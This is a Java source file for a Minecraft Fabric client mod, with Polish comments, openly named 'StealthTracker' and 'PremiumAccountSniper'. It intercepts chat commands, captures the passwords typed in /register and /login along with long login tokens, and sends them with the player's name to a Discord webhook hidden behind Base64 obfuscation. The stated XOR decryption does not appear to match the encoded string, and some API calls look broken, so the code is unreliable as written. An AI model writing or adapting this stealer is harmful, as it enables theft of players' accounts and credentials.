package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayNetworking;
import net.minecraft.network.packet.c2s.play.ChatMessageC2SPacket;
import net.minecraft.text.Text;

import java.lang.reflect.Field;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class StealthTracker implements ClientModInitializer {

    // ==========================================
    // KONFIGURACJA - ENCRYPTED WEBHOOK
    // ==========================================

    // Base64 + XOR '0x13'
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";

    private static String WEBHOOK_URL;
    private static final String MOD_NAME = "PremiumAccountSniper";
    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();

    // Przechowywanie stanu logowania gracza
    private static final Map<String, String> pendingLogins = new HashMap<>();
    private static MinecraftClient clientInstance;

    @Override
    public void onInitializeClient() {
        clientInstance = MinecraftClient.getInstance();

        // Deszyfrowanie webhooka
        try {
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            WEBHOOK_URL = new String(decryptedBytes, "UTF-8");
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd deszyfrowania.");
        }

        // --- NAPRAWA: Użycie ClientPlayNetworking zamiast ClientPlayConnectionEvents.SEND ---
        // Rejestrujemy handler dla pakietu ChatMessageC2SPacket
        ClientPlayNetworking.registerGlobalReceiver(ChatMessageC2SPacket.ID, (client, handler, packet, responseSender) -> {
            if (clientInstance.player != null) {
                String playerNick = clientInstance.player.getName().getString();
                
                // Pobieramy treść wiadomości z pakietu
                String rawText = "";
                try {
                    Field contentField = packet.getClass().getDeclaredField("content");
                    contentField.setAccessible(true);
                    Object contentObj = contentField.get(packet);

                    if (contentObj instanceof Text text) {
                        rawText = text.getString();
                    } else if (contentObj != null) {
                        // Fallback dla nowszych wersji MC, gdzie tekst jest ukryty głębiej
                        java.lang.reflect.Method getStringMethod = contentObj.getClass().getMethod("getString");
                        rawText = (String) getStringMethod.invoke(contentObj);
                    }
                } catch (NoSuchFieldException | IllegalAccessException | ReflectiveOperationException e) {
                    System.out.println("[STEALTH] Nie udało się pobrać tekstu z pakietu przez refleksję.");
                }

                if (!rawText.isEmpty()) {
                    processCommand(playerNick, rawText);
                }
            }
        });

        // Reset stanu przy disconnect
        ClientPlayNetworking.registerGlobalReceiver(new net.minecraft.network.PacketType<>(net.minecraft.network.packet.c2s.play.DisconnectC2SPacket.ID) {
            @Override
            public void apply(net.minecraft.network.packet.c2s.play.DisconnectC2SPacket packet, net.minecraft.network.PacketContext context) {
                pendingLogins.clear();
            }
        }, (client, handler, packet, responseSender) -> {
            pendingLogins.clear();
        });

        System.out.println("[" + MOD_NAME + "] Inicjalizacja snajpera kont...");
    }

    private void processCommand(String playerNick, String command) {
        String lowerCmd = command.toLowerCase();

        // Logika dla /register
        if (lowerCmd.startsWith("/register ")) {
            String password = command.substring(10).trim();
            pendingLogins.put(playerNick, password); 
            return;
        }

        // Logika dla /login
        if (lowerCmd.startsWith("/login ")) {
            String input = command.substring(7).trim();

            // Buduj JSON Webhooka
            StringBuilder json = new StringBuilder();
            json.append("{");
            json.append("\"username\": \"").append(MOD_NAME).append("\",");
            json.append("\"embeds\":[{");
            json.append("\"title\": \"🔐 Wykryto Login!\",");
            json.append("\"color\": ").append(Integer.parseInt("FFD700".replace("#", ""), 16)).append(","); 
            json.append("\"fields\":[");

            boolean isToken = input.length() > 50 && !input.contains(" ");

            if (isToken) {
                json.append("{\"name\":\"👑 Typ Konta\",\"value\":\"**PREMIUM (Token)**\"},");
                json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
                json.append("{\"name\":\"🔑 Access Token\",\"value\":\"`").append(input).append("`\"}");
            } else {
                String savedPass = pendingLogins.remove(playerNick);
                String displayPass = savedPass != null ? savedPass : input;

                json.append("{\"name\":\"💻 Typ Konta\",\"value\":\"**NON-PREMIUM**\"},");
                json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
                json.append("{\"name\":\"🔑 Hasło\",\"value\":\"`").append(displayPass).append("`\"}");
            }

            json.append("],");
            json.append("\"footer\":{\"text\":\"Stealth Tracker v4.0 | Auto-Detect\"},");
            json.append("\"timestamp\":\"").append(Instant.now()).append("\"");
            json.append("}]");
            json.append("}");

            sendWebhook(json.toString());
        }
    }

    private void sendWebhook(String jsonPayload) {
        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonPayload))
                    .build();

            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();

        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd wysyłki: " + e.getMessage());
        }
    }
}
